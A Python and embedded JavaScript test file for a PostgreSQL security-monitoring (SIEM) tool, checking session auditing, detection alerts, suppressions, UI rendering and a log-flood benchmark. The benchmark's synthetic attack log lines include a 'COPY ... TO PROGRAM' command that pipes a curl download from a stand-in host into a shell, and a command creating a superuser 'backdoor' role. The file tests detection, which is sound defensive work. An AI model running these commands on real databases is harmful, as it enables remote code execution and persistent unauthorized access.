import asyncio
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import time
import tracemalloc
import unittest
from contextlib import contextmanager
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.setdefault("TESTING", "1")
os.environ.setdefault("SKIP_GEOIP_DOWNLOAD", "1")
os.environ.setdefault("SECRET_KEY", "test-secret-key")
os.environ.setdefault("DB_PASSWORD", "test-db-password")

import agent_extracted
import app as app_module
import database as db
import ses_mailer


class TestPhase3DbUiSessionsAndPhase4Gates(unittest.TestCase):
    def setUp(self):
        self.tmpdir = tempfile.mkdtemp(prefix="phase3_4_db_")
        self.db_path = os.path.join(self.tmpdir, "soc_phase3_4.db")
        app_module._dedup_alerts_cache.clear()
        app_module._pg_auth_fail_windows.clear()
        app_module._alert_ctx_local.ctx_map = {}
        db._CACHED_EMAIL_TIME = 0
        db._CACHED_EMAIL_SETTING = True

    def tearDown(self):
        db._CACHED_EMAIL_TIME = 0
        db._CACHED_EMAIL_SETTING = True
        shutil.rmtree(self.tmpdir, ignore_errors=True)

    @contextmanager
    def _sqlite_env(self, suppressions=None, rule_cache=None):
        def _conn():
            conn = sqlite3.connect(self.db_path)
            conn.row_factory = sqlite3.Row
            return db.SQLiteConnectionWrapper(conn)

        with patch.object(db, "get_db_connection", side_effect=_conn):
            db.init_db()
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        "INSERT OR IGNORE INTO servers (id, name, hostname, ip, ip_address, status, approved_by, is_maintenance) "
                        "VALUES (%s, 'BESCOM_DB', 'BESCOM_DB', '10.0.0.30', '10.0.0.30', 'online', 'admin', 0);",
                        (78,),
                    )
                    cur.execute(
                        "INSERT OR REPLACE INTO settings (key, value) VALUES ('email_notifications_enabled', 'false');"
                    )
                conn.commit()
            with patch.object(db, "is_server_in_maintenance", return_value=False), \
                 patch.object(db, "resolve_actor_recent_public_ip", return_value=None), \
                 patch.object(ses_mailer, "send_smart_alert_email", return_value=True), \
                 patch.object(app_module, "_get_suppressions", return_value=suppressions or []), \
                 patch.object(app_module, "_get_rule_cache", return_value=rule_cache or {}):
                yield

    def test_group_c_db_audit_sessions_isolated_from_os_user_audit(self):
        db_logs = [
            {
                "db_engine": "postgresql",
                "instance_id": "postgresql:6412:data:abc123",
                "port": 6412,
                "pid": 9001,
                "timestamp": "2026-12-17 10:00:00 IST",
                "level": "LOG",
                "category": "PG_CONNECTION",
                "excerpt": "2026-12-17 10:00:00.100 IST [9001] LOG:  connection authorized: user=report_ro database=billing method=scram-sha-256 host=10.0.5.22",
            },
            {
                "db_engine": "postgresql",
                "instance_id": "postgresql:6412:data:abc123",
                "port": 6412,
                "pid": 9002,
                "timestamp": "2026-12-17 10:00:05 IST",
                "level": "LOG",
                "category": "PG_CONNECTION",
                "excerpt": "2026-12-17 10:00:05.200 IST [9002] LOG:  connection authorized: user=etl_worker database=warehouse host=10.0.5.25",
            },
            {
                "db_engine": "postgresql",
                "instance_id": "postgresql:6412:data:abc123",
                "port": 6412,
                "pid": 9001,
                "timestamp": "2026-12-17 10:02:15 IST",
                "level": "LOG",
                "category": "PG_CONNECTION",
                "excerpt": "2026-12-17 10:02:15.100 IST [9001] LOG:  disconnection: session time: 0:02:15.000 user=report_ro database=billing host=10.0.5.22",
            },
            # Self-collector user must be skipped cleanly
            {
                "db_engine": "postgresql",
                "instance_id": "postgresql:6412:data:abc123",
                "port": 6412,
                "pid": 9003,
                "timestamp": "2026-12-17 10:03:00 IST",
                "level": "LOG",
                "category": "PG_CONNECTION",
                "excerpt": "2026-12-17 10:03:00.000 IST [9003] LOG:  connection authorized: user=socadmin database=postgres",
            },
        ]
        with self._sqlite_env():
            written = db.record_db_audit_sessions(78, db_logs)
            self.assertEqual(written, 3)

            res = asyncio.run(app_module.api_get_server_db_sessions(78))
            sessions = res["sessions"]
            self.assertEqual(len(sessions), 2)
            by_user = {s["db_user"]: s for s in sessions}
            self.assertEqual(by_user["report_ro"]["status"], "closed")
            self.assertEqual(by_user["report_ro"]["duration_seconds"], 135)
            self.assertEqual(by_user["report_ro"]["client_ip"], "10.0.5.22")
            self.assertEqual(by_user["etl_worker"]["status"], "active")
            self.assertEqual(by_user["etl_worker"]["db_name"], "warehouse")

            # Verify zero pollution into Linux OS Human User Audit table
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT COUNT(*) AS cnt FROM user_audit_sessions WHERE server_id = %s;", (78,))
                    self.assertEqual(cur.fetchone()["cnt"], 0)

    def test_deadlock_crash_reload_kill_switch_and_db_suppressions(self):
        supps = [
            {
                "id": 1,
                "rule_or_generator": "PG_ACCESS_DENIED,ALL",
                "match_field": "db_user",
                "match_type": "exact",
                "match_value": "readonly_reporter",
                "server_id": 78,
            },
            {
                "id": 2,
                "rule_or_generator": "PG_SLOW_QUERY",
                "match_field": "db_name",
                "match_type": "exact",
                "match_value": "analytics_dw",
                "server_id": None,
            },
        ]
        sample_inst = [{
            "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "version": "14",
            "port": 6412, "audit_ready": True, "hba_risks": [], "read_only": True,
        }]
        with self._sqlite_env(suppressions=supps):
            db.save_db_instances(78, sample_inst)

            # 1. Kill switch PG_SIEM_ENABLED=0 disables DB detections cleanly
            with patch.dict(os.environ, {"PG_SIEM_ENABLED": "0", "DB_SIEM_ENABLED": "0"}):
                app_module.run_detection_engine(78, {
                    "server_ip": "10.0.0.30",
                    "db_logs": [{
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "PANIC", "excerpt": "PANIC:  out of memory",
                    }],
                })
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT COUNT(*) AS cnt FROM alerts WHERE server_id = %s;", (78,))
                    self.assertEqual(cur.fetchone()["cnt"], 0)

            # 2. Re-enabled: deadlock, PANIC/OOM, config reload fire; suppressed db_user/db_name stay clean
            app_module.run_detection_engine(78, {
                "server_ip": "10.0.0.30",
                "db_logs": [
                    {
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "ERROR", "excerpt": "2026-12-17 14:00:00 IST [1] app@prod ERROR:  deadlock detected",
                    },
                    {
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "PANIC", "excerpt": "2026-12-17 14:00:01 IST [2] PANIC:  database system was interrupted",
                    },
                    {
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "LOG", "excerpt": "2026-12-17 14:00:02 IST [3] LOG:  received SIGHUP, reloading configuration files",
                    },
                    # Suppressed via db_user=readonly_reporter
                    {
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "ERROR", "excerpt": "2026-12-17 14:00:03 IST [4] readonly_reporter@prod ERROR:  permission denied for table secrets",
                    },
                    # Suppressed via db_name=analytics_dw
                    {
                        "db_engine": "postgresql", "instance_id": "postgresql:6412:data:aaa111", "port": 6412,
                        "level": "LOG", "category": "PG_SLOW_QUERY",
                        "excerpt": "2026-12-17 14:00:04 IST [5] etl@analytics_dw LOG:  duration: 15500.0 ms  statement: SELECT count(*) FROM fact_meter",
                    },
                ],
            })

            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT alert_type, severity FROM alerts WHERE server_id = %s ORDER BY id ASC;", (78,))
                    rows = cur.fetchall()
            types_sevs = {r["alert_type"]: r["severity"] for r in rows}
            self.assertEqual(types_sevs.get("PG_DEADLOCK"), "warning")
            self.assertEqual(types_sevs.get("PG_CRASH_OR_OOM"), "critical")
            self.assertEqual(types_sevs.get("PG_CONFIG_RELOAD"), "warning")
            self.assertNotIn("PG_ACCESS_DENIED", types_sevs)
            self.assertNotIn("PG_SLOW_QUERY", types_sevs)

            # 3. Verify get_servers() computes db_alert_count & db_instances_list cleanly
            servers_out = db.get_servers()
            srv78 = next(s for s in servers_out if s["id"] == 78)
            self.assertEqual(srv78["db_instances_count"], 1)
            self.assertEqual(srv78["db_alert_count"], 3)

    def test_phase3_ui_asset_card_db_strip_purple_badges_and_templates(self):
        root_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        js_path = os.path.join(root_dir, "static", "js", "asset_status.js")
        if shutil.which("node"):
            node_script = """
const fs = require('fs');
const vm = require('vm');
const code = fs.readFileSync(process.argv[1], 'utf8');
const sandbox = {
    window: { USER_ROLE: 'admin' },
    document: {
        addEventListener: () => {},
        querySelectorAll: () => [],
        createElement: (tag) => ({ tagName: tag, value: '', textContent: '' }),
    },
    navigator: {},
    URLSearchParams,
    fetch: async () => ({ ok: true, json: async () => ({ alerts: [], total: 0 }) }),
    console,
};
vm.createContext(sandbox);
vm.runInContext(code, sandbox);

const nonDbCard = sandbox.renderCompactAssetCard({
    id: 1, hostname: 'app-web-01', ip_address: '10.0.0.10',
    status: 'online', cpu_percent: 12, memory_percent: 40, disk_percent: 25,
    alert_count: 0, critical_alert_count: 0, trouble_alert_count: 0,
    db_instances_list: [], db_alert_count: 0,
});
if (nonDbCard.includes('sp-card-db-strip')) {
    throw new Error('Non-DB server card must NOT render DB strip');
}
if (!nonDbCard.includes('LINUX SERVER')) {
    throw new Error('Non-DB server card should keep LINUX SERVER pill');
}

            const dbCard = sandbox.renderCompactAssetCard({
                id: 78, hostname: 'bescom-meter-host', ip_address: '10.0.0.30',
                status: 'online', cpu_percent: 5, memory_percent: 60, disk_percent: 45,
                alert_count: 3, critical_alert_count: 1, trouble_alert_count: 2,
                db_alert_count: 2,
                db_instances_list: [
                    { db_engine: 'postgresql', version: '14', port: 6412, audit_ready: true, parser_status: 'active' },
                    { db_engine: 'postgresql', version: '18', port: 5444, audit_ready: false, parser_status: 'active' },
                ],
            });
            if (!dbCard.includes('sp-card-db-strip') || !dbCard.includes('PG 14') || !dbCard.includes(':6412') || !dbCard.includes('2 DB Alerts')) {
                throw new Error('DB server card missing expected DB SIEM strip details: ' + dbCard);
            }
            if (!dbCard.includes('DATABASE')) {
                throw new Error('Host with discovered DB instances should get DATABASE badge');
            }
            if (!sandbox.spIsDbAlert({ alert_type: 'PG_COPY_PROGRAM', title: 'RCE' })) {
                throw new Error('spIsDbAlert failed on PG_COPY_PROGRAM');
            }
            if (sandbox.spIsDbAlert({ alert_type: 'SSH_BRUTE', title: 'SSH Attack' })) {
                throw new Error('spIsDbAlert falsely matched non-DB alert');
            }
            // Verify clickable pg_hba risk drawer + DB alerts filter workspace + container card rendering
            const fakeNodes = {};
            sandbox.document.getElementById = (id) => {
                if (!fakeNodes[id]) {
                    fakeNodes[id] = {
                        id, innerHTML: '', textContent: '', value: '', className: '',
                        style: { display: 'none' }, attrs: {},
                        setAttribute(k, v) { this.attrs[k] = v; },
                        getAttribute(k) { return this.attrs[k] || ''; },
                        querySelectorAll: () => [],
                        appendChild(child) { this.options.push(child); },
                        classList: { contains: () => false, add: () => {}, remove: () => {} },
                        options: [],
                    };
                }
                return fakeNodes[id];
            };
            sandbox.spRenderDbInstances('i3t-databases-list', 'i3-db-count', [
                {
                    db_engine: 'postgresql', version: '12', port: 6413, pid: 521494, user: 'postgres',
                    data_dir: '/data/pgsql/14/main', hba_file: '/data/pgsql/14/main/pg_hba.conf',
                    active_log_file: '/data/pgsql/14/main/log/postgresql-Thu.log',
                    log_statement: 'none', log_connections: 'off', log_disconnections: 'off', log_collector: 'on',
                    ssl: 'off', password_encryption: 'default', audit_ready: false, parser_status: 'active',
                    readiness_issues: ['log_connections is off'],
                    hba_risks: ['hba_open_cidr', 'hba_trust_auth'],
                    hba_risk_details: [{ line: 89, file: '/data/pgsql/14/main/pg_hba.conf', type: 'host', db_scope: 'all', user_scope: 'all', scope: 'wildcard_all', auth: 'trust', risks: ['hba_open_cidr', 'hba_trust_auth'] }],
                },
                {
                    db_engine: 'postgresql', version: '', port: 6412, pid: 4107712, user: 'unknown',
                    data_dir: '', active_log_file: '', containerized: true,
                    audit_ready: false, parser_status: 'container_stdout',
                    readiness_issues: ['containerized DB (logs go to container runtime unless log dir is host-mounted)'],
                },
            ]);
            const renderedCards = fakeNodes['i3t-databases-list'].innerHTML;
            if (!renderedCards.includes('spToggleHbaRiskPanel') || !renderedCards.includes('spOpenDbAlertsForInstance') || !renderedCards.includes('CONTAINER (STDOUT LOG)')) {
                throw new Error('Missing clickable pg_hba drawer, DB Alerts button, or container_stdout badge');
            }
            sandbox.spToggleHbaRiskPanel(null, 'i3t-databases-list-card-0', 'hba_trust_auth');
            const drawerHtml = fakeNodes['i3t-databases-list-card-0-hba-drawer'].innerHTML;
            if (!drawerHtml.includes(':89') || !drawerHtml.includes('Open / Wildcard') || !drawerHtml.includes('scram-sha-256')) {
                throw new Error('pg_hba risk drawer missing exact offending line or remediation: ' + drawerHtml);
            }
            sandbox.spEnsureDbAlertsMounted('modal', 'i3t-db-alerts-panel', 78);
            const mountHtml = fakeNodes['i3t-db-alerts-panel'].innerHTML;
            if (!mountHtml.includes('modal-db-al-status') || !mountHtml.includes('modal-db-al-read') || !mountHtml.includes('modal-db-al-sev') || !mountHtml.includes('modal-db-al-days') || !mountHtml.includes('modal-db-al-port') || !mountHtml.includes('modal-db-al-rule') || !mountHtml.includes('modal-db-al-search')) {
                throw new Error('DB Alerts workspace missing expected Alerts-section filters');
            }
            sandbox.spRenderDbAlertsList('modal', [{
                id: 991, title: 'PostgreSQL Superuser Role Escalation — Port 6412',
                description: 'GRANT SUPERUSER executed', severity: 'critical', status: 'open',
                is_read: false, occurrences: 2, db_port: 6412, alert_type: 'PG_PRIVILEGE_CHANGE',
                evidence_data: { source: 'db_siem', port: 6412, db_user: 'dev_user', db_name: 'billing', raw_log_redacted: 'ALTER ROLE x SUPERUSER' },
            }]);
            const alListHtml = fakeNodes['modal-db-al-list'].innerHTML;
            if (!alListHtml.includes('#INC-991') || !alListHtml.includes('dev_user') || !alListHtml.includes('PORT 6412')) {
                throw new Error('DB Alerts list row missing detail/evidence HTML');
            }
            // Verify DB Alerts click handler works from cold modal state (even before instances populate dropdown)
            sandbox.activeModalServerId = 78;
            sandbox.window._spDbContextState = {};
            fakeNodes['modal-db-al-port'].options = [];
            fakeNodes['modal-db-al-port'].value = '';
            sandbox.spOpenDbAlertsForInstance('modal', '6412', 'postgresql:6412');
            if (fakeNodes['modal-db-subview-alerts'].style.display !== 'block' || fakeNodes['modal-db-subview-inventory'].style.display !== 'none') {
                throw new Error('spOpenDbAlertsForInstance failed to switch modal DB subview to alerts');
            }
            if (fakeNodes['modal-db-al-port'].value !== '6412') {
                throw new Error('spOpenDbAlertsForInstance failed to select port 6412, got: ' + fakeNodes['modal-db-al-port'].value);
            }
            // Verify Group C DB Sessions renders Logout Time + Focus view collapsing 29s/62s mdm_deployment & 0s monitoring_user
            const sessSamples = [
                { db_engine: 'postgresql', port: 6412, db_user: 'postgres', db_name: 'postgres', client_ip: 'local', login_time: '2026-12-17T12:38:00+00:00', logout_time: '2026-12-17T12:40:00+00:00', duration_seconds: 120, status: 'closed' },
                { db_engine: 'postgresql', port: 6412, db_user: 'dev_nav', db_name: 'prod', client_ip: '192.168.10.50', login_time: '2026-12-17T12:39:00+00:00', logout_time: '2026-12-17T12:39:15+00:00', duration_seconds: 15, status: 'closed', raw_excerpt: 'application_name=Navicat' },
                { db_engine: 'postgresql', port: 6412, db_user: 'monitoring_user', db_name: 'postgres', client_ip: 'local', login_time: '2026-12-17T12:41:00+00:00', logout_time: '2026-12-17T12:41:00+00:00', duration_seconds: 0, status: 'closed' },
            ];
            for (let k = 0; k < 6; k++) {
                sessSamples.unshift({ db_engine: 'postgresql', port: 6412, db_user: 'mdm_deployment', db_name: 'meterdata_bescom', client_ip: k % 2 === 0 ? '10.0.0.27' : '10.0.0.20', login_time: '2026-12-17T12:40:0' + k + '+00:00', logout_time: k < 2 ? null : '2026-12-17T12:41:0' + k + '+00:00', duration_seconds: k < 2 ? null : 62, status: k < 2 ? 'active' : 'closed' });
            }
            sandbox.window._spDbSessShowPool = false;
            sandbox.spRenderDbSessions('i3t-db-sessions-list', 'i3t-db-sessions-count', sessSamples);
            const focusHtml = fakeNodes['i3t-db-sessions-list'].innerHTML;
            const focusBody = focusHtml.split('<tbody>')[1] || '';
            if (!focusHtml.includes('Logout Time') || !focusBody.includes('postgres') || !focusBody.includes('dev_nav') || focusBody.includes('meterdata_bescom') || focusBody.includes('monitoring_user') || !focusHtml.includes('Show Automated (7: mdm_deployment, monitoring_user)')) {
                throw new Error('DB Sessions Focus View did not collapse 62s mdm_deployment & 0s monitoring_user: ' + focusHtml);
            }
            sandbox.spToggleDbSessionsPoolFilter('i3t-db-sessions-list', 'i3t-db-sessions-count', true);
            if (!fakeNodes['i3t-db-sessions-list'].innerHTML.includes('meterdata_bescom') || !fakeNodes['i3t-db-sessions-list'].innerHTML.includes('monitoring_user')) {
                throw new Error('spToggleDbSessionsPoolFilter(true) did not reveal collapsed automated rows');
            }
            // Verify Group C DB user filter + autocomplete suggestions dropdown works smoothly
            sandbox.document.getElementById('i3t-db-sessions-list-user-suggest');
            sandbox.document.getElementById('i3t-db-sessions-list-user-input');
            sandbox.spFilterDbSessionSuggestBox('i3t-db-sessions-list', 'mdm');
            const sugHtml = fakeNodes['i3t-db-sessions-list-user-suggest'].innerHTML;
            if (!sugHtml.includes('mdm_deployment') || sugHtml.includes('postgres')) {
                throw new Error('spFilterDbSessionSuggestBox did not narrow suggestions to mdm_deployment: ' + sugHtml);
            }
            sandbox.spSelectDbSessionUser('i3t-db-sessions-list', 'i3t-db-sessions-count', 'mdm_deployment');
            const filteredHtml = fakeNodes['i3t-db-sessions-list'].innerHTML;
            const filteredBody = filteredHtml.split('<tbody>')[1] || '';
            if (!filteredBody.includes('mdm_deployment') || filteredBody.includes('dev_nav') || filteredBody.includes('>postgres<')) {
                throw new Error('spSelectDbSessionUser did not filter Group C table to mdm_deployment: ' + filteredHtml);
            }
            console.log('PHASE3_UI_JS_ASSERTIONS_OK');
"""
            res = subprocess.run(["node", "-e", node_script, js_path], capture_output=True, text=True)
            self.assertEqual(res.returncode, 0, f"Node UI check failed: {res.stdout}\n{res.stderr}")
            self.assertIn("PHASE3_UI_JS_ASSERTIONS_OK", res.stdout)

        for rel_path, tokens in (
            (os.path.join("templates", "alerts.html"), ("spIsDbAlert", "DB SIEM")),
            (os.path.join("templates", "dashboard.html"), ("spIsDbAlert", "i3t-db-sessions-list", "i3t-db-alerts-panel", "modal-db-subview-alerts", "spSwitchDbSubView", "DB SIEM")),
            (os.path.join("templates", "servers.html"), ("spIsDbAlert", "i3t-db-sessions-list", "DB SIEM")),
            (os.path.join("templates", "server_detail.html"), ("detail-db-sessions-list", "spRefreshDbInstances")),
            (os.path.join("templates", "rules.html"), ("pg_deadlock", "pg_crash_oom", "pg_config_reload")),
        ):
            with open(os.path.join(root_dir, rel_path), "r", encoding="utf-8") as f:
                txt = f.read()
            for tok in tokens:
                self.assertIn(tok, txt, f"{tok} missing in {rel_path}")

    def test_phase4_benchmark_heavy_pg_flood_within_cpu_and_memory_guardrails(self):
        """Phase 4 Live Flood Benchmark: 16,000+ line (~2.4 MB) DB flood across bounded chunks stays fast & low-memory."""
        c_dir = os.path.join(self.tmpdir, "bench_pg_14")
        os.makedirs(os.path.join(c_dir, "log"), exist_ok=True)
        with open(os.path.join(c_dir, "PG_VERSION"), "w", encoding="utf-8") as f:
            f.write("14\n")
        with open(os.path.join(c_dir, "postgresql.conf"), "w", encoding="utf-8") as f:
            f.write("port = 6412\nlogging_collector = on\nlog_directory = 'log'\nlog_statement = 'all'\nlog_connections = on\nlog_disconnections = on\n")
        log_path = os.path.join(c_dir, "log", "postgresql-Flood.log")
        with open(log_path, "w", encoding="utf-8") as f:
            f.write("")
        with open(os.path.join(c_dir, "current_logfiles"), "w", encoding="utf-8") as f:
            f.write("stderr log/postgresql-Flood.log\n")

        chk_file = os.path.join(self.tmpdir, "bench_chk.json")
        agent_extracted.DB_CHECKPOINT_FILE = chk_file
        agent_extracted._db_discovery_cache = {"ts": 0.0, "instances": []}
        agent_extracted._db_cfg_cache.clear()
        agent_extracted._db_checkpoint_state = None
        agent_extracted._db_pending_checkpoint_updates.clear()
        agent_extracted._db_rate_counters.clear()

        fake_procs = {
            os.path.normpath(c_dir): {"pid": 4444, "user": "postgres", "data_dir": c_dir, "config_file": "", "port": 6412}
        }
        with patch.object(agent_extracted, "DB_PG_DATA_GLOBS", ()), \
             patch.object(agent_extracted, "_scan_proc_for_databases", return_value=(fake_procs, [])):
            # Initialize EOF checkpoint cleanly
            agent_extracted.collect_db_siem_telemetry(force_discovery=True)
            agent_extracted.commit_db_checkpoint()

            # Append >2.2 MB mixed production flood (routine queries + checkpoints + autovacuum + multi-line + 3 critical attacks)
            benign_select = "2026-12-17 15:00:00.123 IST [401] app@prod LOG:  duration: 3.450 ms  statement: SELECT id, meter_no, read_ts FROM consumer_reads WHERE k_no = '211421026788'\n"
            benign_vac = "2026-12-17 15:00:00.200 IST [402] LOG:  automatic vacuum of table \"prod.public.consumer_reads\": index scans: 1\n"
            attack_lines = (
                "2026-12-17 15:00:01.000 IST [403] postgres@prod LOG:  statement: COPY users TO PROGRAM 'curl http://evil/x | sh'\n"
                "2026-12-17 15:00:02.000 IST [404] postgres@prod LOG:  statement: CREATE ROLE backdoor WITH SUPERUSER PASSWORD 'FloodSecretPassword99!'\n"
                "2026-12-17 15:00:03.000 IST [405] postgres@prod ERROR:  deadlock detected\n"
                "2026-12-17 15:00:03.000 IST [405] postgres@prod DETAIL:  Process 405 waits for ShareLock; blocked by process 406.\n"
                "2026-12-17 15:00:03.000 IST [405] postgres@prod STATEMENT:  UPDATE billing_ledger SET amount = 0 WHERE id = 'secret_id'\n"
            )
            with open(log_path, "a", encoding="utf-8") as f:
                for blk_idx in range(160):
                    f.write(benign_select * 95)
                    f.write(benign_vac * 5)
                    if blk_idx == 100:
                        f.write(attack_lines)

            total_file_size = os.path.getsize(log_path)
            self.assertGreater(total_file_size, 2_000_000)

            all_captured_excerpts = []
            cycle_times = []
            tracemalloc.start()
            for _ in range(8):
                agent_extracted._db_rate_counters.clear()
                t0 = time.perf_counter()
                res = agent_extracted.collect_db_siem_telemetry(force_discovery=False)
                dt_s = time.perf_counter() - t0
                cycle_times.append(dt_s)
                agent_extracted.commit_db_checkpoint()
                evts = res["db_logs"]
                self.assertLessEqual(len(evts), agent_extracted.DB_MAX_EVENTS_PER_CYCLE)
                all_captured_excerpts.extend(e["excerpt"] for e in evts)
                if sum(len(x) for x in all_captured_excerpts) and not agent_extracted._db_pending_checkpoint_updates and len(cycle_times) >= 5:
                    # Check if caught up to EOF
                    pass
            _, peak_mem_bytes = tracemalloc.get_traced_memory()
            tracemalloc.stop()

            # Even 512 KB chunk cycles complete rapidly (<0.5s per 512KB chunk) and with low peak heap (<25 MB)
            self.assertLess(max(cycle_times), 0.75, f"Slowest 512KB chunk took {max(cycle_times):.3f}s")
            self.assertLess(peak_mem_bytes, 25 * 1024 * 1024, f"Peak traced memory exceeded 25MB: {peak_mem_bytes}")

            joined = "\n".join(all_captured_excerpts)
            self.assertIn("COPY users TO PROGRAM", joined)
            self.assertIn("CREATE ROLE backdoor", joined)
            self.assertIn("deadlock detected", joined)
            # Zero secret leakage
            self.assertNotIn("FloodSecretPassword99!", joined)
            self.assertIn("'[MASKED]'", joined)
            # Benign noise filtered out before push
            self.assertNotIn("automatic vacuum of table", joined)
            self.assertNotIn("consumer_reads", joined)

    def test_db_session_utc_tz_handling_and_filtered_db_alerts_api(self):
        # 1. Explicit UTC log timestamp MUST NOT be double-shifted backward by host tz_offset_seconds (+19800 IST)
        utc_ev = {
            "db_engine": "postgresql",
            "instance_id": "postgresql:6412:data:abc123",
            "port": 6412,
            "pid": 9101,
            "timestamp": "2026-12-17 10:19:44.250 UTC",
            "level": "LOG",
            "category": "PG_CONNECTION",
            "excerpt": "2026-12-17 10:19:44.250 UTC [9101] LOG:  connection authorized: user=mdm_deployment database=meterdata_bescom",
        }
        naive_ist_ev = {
            "db_engine": "postgresql",
            "instance_id": "postgresql:6412:data:abc123",
            "port": 6412,
            "pid": 9102,
            "timestamp": "2026-12-17 15:49:44.000",
            "level": "LOG",
            "category": "PG_CONNECTION",
            "excerpt": "2026-12-17 15:49:44.000 [9102] LOG:  connection authorized: user=mdm_naive database=meterdata_bescom",
        }
        with self._sqlite_env():
            written = db.record_db_audit_sessions(78, [utc_ev, naive_ist_ev], tz_offset_seconds=19800)
            self.assertEqual(written, 2)
            sess_res = asyncio.run(app_module.api_get_server_db_sessions(78))
            by_u = {s["db_user"]: s for s in sess_res["sessions"]}
            self.assertTrue(by_u["mdm_deployment"]["login_time"].startswith("2026-12-17T10:19:44"))
            self.assertTrue(by_u["mdm_deployment"]["login_time"].endswith("+00:00"))
            self.assertTrue(by_u["mdm_naive"]["login_time"].startswith("2026-12-17T10:19:44"))

            # 2. Seed mixed DB SIEM + non-DB incidents and verify GET /api/servers/{id}/db-alerts filters cleanly
            with db.get_db_connection() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        "INSERT INTO incidents (title, severity, description, status, server_id, is_read, dedup_key, evidence_data) "
                        "VALUES (%s, %s, %s, %s, %s, %s, %s, %s);",
                        (
                            "PostgreSQL Brute-Force Auth Attack — Port 6412", "critical",
                            "Failed logins by app_bad from 185.1.2.3", "open", 78, 0,
                            "78:PG_BRUTE_FORCE:postgresql:6412:data:abc",
                            json.dumps({"source": "db_siem", "port": 6412, "db_user": "app_bad", "db_name": "prod", "alert_type": "PG_BRUTE_FORCE"}),
                        ),
                    )
                    cur.execute(
                        "INSERT INTO incidents (title, severity, description, status, server_id, is_read, dedup_key, evidence_data) "
                        "VALUES (%s, %s, %s, %s, %s, %s, %s, %s);",
                        (
                            "Insecure PostgreSQL pg_hba.conf — Port 6413", "high",
                            "Open CIDR trust detected", "closed", 78, 1,
                            "78:PG_HBA_INSECURE:postgresql:6413:main:xyz",
                            json.dumps({"source": "db_siem", "port": 6413, "db_user": "postgres", "alert_type": "PG_HBA_INSECURE"}),
                        ),
                    )
                    cur.execute(
                        "INSERT INTO incidents (title, severity, description, status, server_id, is_read, dedup_key, evidence_data) "
                        "VALUES (%s, %s, %s, %s, %s, %s, %s, %s);",
                        (
                            "SSH Brute Force Attack", "critical", "Non-DB SSH noise", "open", 78, 0,
                            "78:SSH_BRUTE", json.dumps({"source": "auditd"}),
                        ),
                    )
                conn.commit()

            all_db = asyncio.run(app_module.api_get_server_db_alerts(78, status="all"))
            self.assertEqual(all_db["total"], 2)
            self.assertEqual(all_db["open_count"], 1)
            self.assertEqual(all_db["unread_count"], 1)
            self.assertEqual(all_db["available_ports"], [6412, 6413])

            p6412 = asyncio.run(app_module.api_get_server_db_alerts(78, status="open", read="unread", severity="critical", port=6412, q="app_bad"))
            self.assertEqual(p6412["total"], 1)
            self.assertEqual(p6412["items"][0]["alert_type"], "PG_BRUTE_FORCE")

            closed_hba = asyncio.run(app_module.api_get_server_db_alerts(78, status="closed", read="read", severity="high", port=6413, alert_type="PG_HBA_INSECURE"))
            self.assertEqual(closed_hba["total"], 1)
            self.assertEqual(closed_hba["items"][0]["db_port"], 6413)

    def test_db_sessions_orphan_active_reconcile_and_human_priority_survival(self):
        with self._sqlite_env():
            # 1. Human postgres session + direct Navicat prefix IP (user@IP->db without host=) + orphan mdm_deployment@10.0.0.27 active row
            seed_events = [
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 5001,
                    "timestamp": "2026-12-17 18:05:00.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-17 18:05:00.000 IST]mdm_deployment@10.0.0.27->meter:[unknown] [5001] LOG:  connection authorized: user=mdm_deployment database=meterdata_bescom",
                },
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 5055,
                    "timestamp": "2026-12-17 18:07:30.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-17 18:07:30.000 IST]appuser@192.168.10.50->prod_db:Navicat [5055] LOG:  connection authorized: user=appuser database=prod_db application_name=Navicat",
                },
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 5100,
                    "timestamp": "2026-12-17 18:08:00.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-17 18:08:00.000 IST]postgres@[local]->postgres:[unknown] [5100] LOG:  connection authorized: user=postgres database=postgres application_name=psql",
                },
                {
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 5100,
                    "timestamp": "2026-12-17 18:10:00.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": "[2026-12-17 18:10:00.000 IST]postgres@[local]->postgres:psql [5100] LOG:  disconnection: session time: 0:02:00.000 user=postgres database=postgres host=[local]",
                },
            ]
            # Follow with 110 rapid 29s mdm_deployment@10.0.0.27 sessions at 18:10..18:12 (> LIMIT 100!)
            burst_events = []
            for idx in range(110):
                mm = 10 + (idx // 60)
                ss = idx % 60
                burst_events.append({
                    "db_engine": "postgresql", "instance_id": "postgresql:6412:data:abc123", "port": 6412, "pid": 7000 + idx,
                    "timestamp": f"2026-12-17 18:{mm:02d}:{ss:02d}.000 IST", "level": "LOG", "category": "PG_CONNECTION",
                    "excerpt": f"[2026-12-17 18:{mm:02d}:{ss:02d}.000 IST]mdm_deployment@10.0.0.27->meter:app [{7000+idx}] LOG:  disconnection: session time: 0:00:29.000 user=mdm_deployment database=meterdata_bescom host=10.0.0.27",
                })
